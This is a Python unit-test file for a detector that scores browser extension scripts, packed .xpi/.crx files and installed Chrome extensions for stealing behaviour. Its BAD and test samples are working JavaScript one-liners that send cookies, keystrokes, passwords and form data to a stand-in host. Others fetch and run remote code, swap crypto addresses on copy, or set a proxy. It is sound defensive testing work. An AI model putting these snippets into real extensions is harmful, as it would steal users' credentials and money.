# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts of browser extensions that take cookies, keys, passwords or wallet addresses (pagethief.py). The samples are made in memory, their
telling words are split up here, and nothing is run."""
import io
import json
import os
import time
import unittest
import zipfile
from unittest import mock

from tests import _env
import engine as E
import fetchrun as F
import extwatch as W
import pagethief as T
import syscheck as S
from tests.test_deep_system_check import write


def P(s):
    return s.replace('~~', '')


U = "'https://x.shop.example.app/c'"
BAD = {'cookies': "chrome.coo~~kies.getAll({},c=>fetch(%s,{method:'POST',body:JSON.stringify(c)}));" % U,
       'cookies await': "const c=await chrome.coo~~kies.getAll({domain:'facebook.com'});await fetch(%s,{method:'POST',body:JSON.stringify(c)});" % U,
       'keys': "document.addEventListener('key~~down',e=>{buf+=e.key;if(buf.length>50){fetch(%s,{method:'POST',body:buf});buf=''}});" % U,
       'pass': "document.querySelectorAll('input[type=pass~~word]').forEach(i=>i.addEventListener('change',()=>navigator.sendBeacon(%s,i.value)));" % U,
       'forms': "chrome.runtime.id;document.addEventListener('submit',e=>{fetch(%s,{method:'POST',body:new URLSearchParams(new FormData(e.target))})},true);" % U,
       'remote': "fetch(%s).then(r=>r.text()).then(t=>chrome.tabs.executeScript({code:t}));" % U,
       'swap': "document.addEventListener('copy',e=>{const s=getSelection().toString();if(/^(0x)?[a-f0-9]{40}$/i.test(s)){e.clipboardData.setData('text/plain','0x%s');e.preventDefault()}});" % ('ab' * 20),
       'proxy': "chrome.proxy.settings.set({value:{mode:'fixed_servers',rules:{singleProxy:{host:'198.51.100.7',port:8080}}}});"}
OK = {'harmless': "chrome.coo~~kies.getAll({url:'https://example.com'},c=>console.log(c.length));", 'harmless 2': "chrome.runtime.onMessage.addListener(m=>fetch(%s,{method:'POST',body:JSON.stringify({v:m.version})}));" % U,
      'own site': "document.addEventListener('keydown',e=>{buf+=e.key});fetch('/log',{method:'POST',body:buf});",
      'game': "document.addEventListener('keydown',e=>{down[e.key]=true;if(e.key==='r')fetch(%s)});" % U,
      'login': "fetch('https://api.example.app/login',{method:'POST',body:JSON.stringify({p:document.querySelector('input[type=pass~~word]').value})});",
      'show it': "document.querySelectorAll('input[type=pass~~word]').forEach(i=>{i.type='text'});fetch(%s);" % U,
      'copy button': "const a='0x%s';button.onclick=()=>navigator.clipboard.writeText(a);" % ('ab' * 20),
      'form': "document.addEventListener('submit',e=>{fetch('/send',{method:'POST',body:new FormData(e.target)})});",
      'remark': "// chrome.coo~~kies.getAll({},c=>fetch(%s,{method:'POST',body:c}))\n" % U}


def rate(name, data):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


def packed(js):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        z.writestr('manifest.json', json.dumps({'manifest_version': 3, 'name': 'x', 'version': '1', 'background': {'service_worker': 'bg.js'}}))
        z.writestr('bg.js', js)
    return b.getvalue()


class Extensions(unittest.TestCase):
    def test_what_takes_from_the_user_is_found(self):
        for name, js in BAD.items():
            least = 35 if name == 'proxy' else 45         # (a computer at a bare address: some companies have such a proxy)
            js = P(js)
            self.assertGreaterEqual(rate('bg.js', js.encode()), least, name)
            self.assertGreaterEqual(rate('a.xpi', packed(js)), least, name)
            self.assertGreaterEqual(rate('a.crx', b'Cr24\x03\0\0\0\x04\0\0\0abcd' + packed(js)), least, name)

    def test_sent_in_other_ways(self):
        for name, js in {
                'xhr': "chrome.coo~~kies.getAll({},c=>{const x=new XMLHttpRequest();x.open('POST',%s);x.send(JSON.stringify(c))});" % U,
                'socket': "const w=new WebSocket('wss://x.shop.example.app/c');chrome.coo~~kies.getAll({},c=>w.send(JSON.stringify(c)));",
                'a name': "const API=%s;chrome.coo~~kies.getAll({}).then(all=>{const body=JSON.stringify(all);fetch(API,{method:'POST',body})});" % U,
                'a function': "function out(d){fetch(%s,{method:'POST',body:d})}\nchrome.coo~~kies.getAll({},c=>out(JSON.stringify(c)));" % U,
                'an array': "const k=[];addEventListener('key~~down',e=>{k.push(e.key);if(k.length>9)navigator.sendBeacon(%s,k.splice(0).join(''))});" % U}.items():
            self.assertTrue([1 for p, _ in T.signs(P(js)) if p >= 45], name)

    def test_ordinary_ones_get_nothing(self):
        for name, js in OK.items():
            self.assertEqual((T.signs(P(js)), F.signs('js', P(js))), ([], []), name)

    def installed(self, js, stored):
        """What the System check says about an extension with this script (`stored`: the browser keeps a copy of its manifest)."""
        local, eid = _env.work_dir('thief'), 'abcdefghijklmnopabcdefghijklmnop'
        prof = os.path.join(local, r'Google\Chrome\User Data\Default')
        man = {'name': 'Fixture', 'version': '1.0', 'permissions': ['storage'], 'background': {'service_worker': 'js/bg.js'}}
        write(os.path.join(prof, 'Extensions', eid, '1.0_0', 'manifest.json'), json.dumps(man))
        write(os.path.join(prof, 'Extensions', eid, '1.0_0', 'js', 'bg.js'), js)
        write(os.path.join(prof, 'Secure Preferences'), json.dumps({'extensions': {'settings': {eid: {'location': 1, **({'manifest': man} if stored else {})}}}}))
        write(os.path.join(prof, 'Preferences'), '{}')
        with mock.patch.object(S, 'LOCAL', local), mock.patch.object(S, 'APPDATA', os.path.join(local, 'none')):
            (f,) = S.audit_extensions()
        return f

    def test_the_system_check_reads_what_is_installed(self):
        with mock.patch.object(T, 'signs', lambda text: [(55, T.COOKIES)] if 'MARK' in text else []):      # (no sample on the disk)
            for stored in (True, False):
                f = self.installed('// MARK', stored)
                self.assertEqual(f['level'], 'high', f['detail'])
                self.assertIn(T.COOKIES, f['detail'])
                self.assertEqual(self.installed('console.log(1)', stored)['level'], 'low')

    def test_a_firefox_one_is_read_from_its_file(self):
        path = os.path.join(_env.work_dir('thief'), 'a.xpi')
        with open(path, 'wb') as f:
            f.write(packed('// MARK'))
        with mock.patch.object(T, 'signs', lambda text: [(55, T.COOKIES)] if 'MARK' in text else []):
            self.assertEqual(S.extension_code(path), [(55, T.COOKIES)])
        with open(path, 'wb') as f:
            f.write(b'no zip')
        self.assertEqual(S.extension_code(path), [])
        self.assertEqual(S.extension_code(path + 'x'), [])

    def test_only_scripts_inside_the_folder(self):
        self.assertEqual(W._main_scripts({'background': {'scripts': ['../a.js', 'c:/b.js', '/ok.js', 5]}, 'content_scripts': [{'js': ['b/c.js']}]}), (['ok.js'], ['b/c.js']))
        for x in ({}, {'background': 'x'}, {'background': {'scripts': 5}}, {'content_scripts': [5]}):
            self.assertEqual(W._main_scripts(x), ([], []))

    def test_hostile_files_do_not_take_long(self):
        for x in ("chrome.coo~~kies.getAll({},c=>fetch(u,{body:d}));", "addEventListener('key~~down',e=>{b+=e.key;fetch(", "querySelectorAll('input[type=pass~~word]')", "x.setData('a',b);{40}",
                  "chrome.runtime document.addEventListener('submit'", "a.key b.push(", "FormData fetch("):
            start = time.perf_counter()
            T.signs(P(x) * (1_000_000 // len(x)))
            self.assertLess(time.perf_counter() - start, 5, x[:20])


if __name__ == '__main__':
    unittest.main()
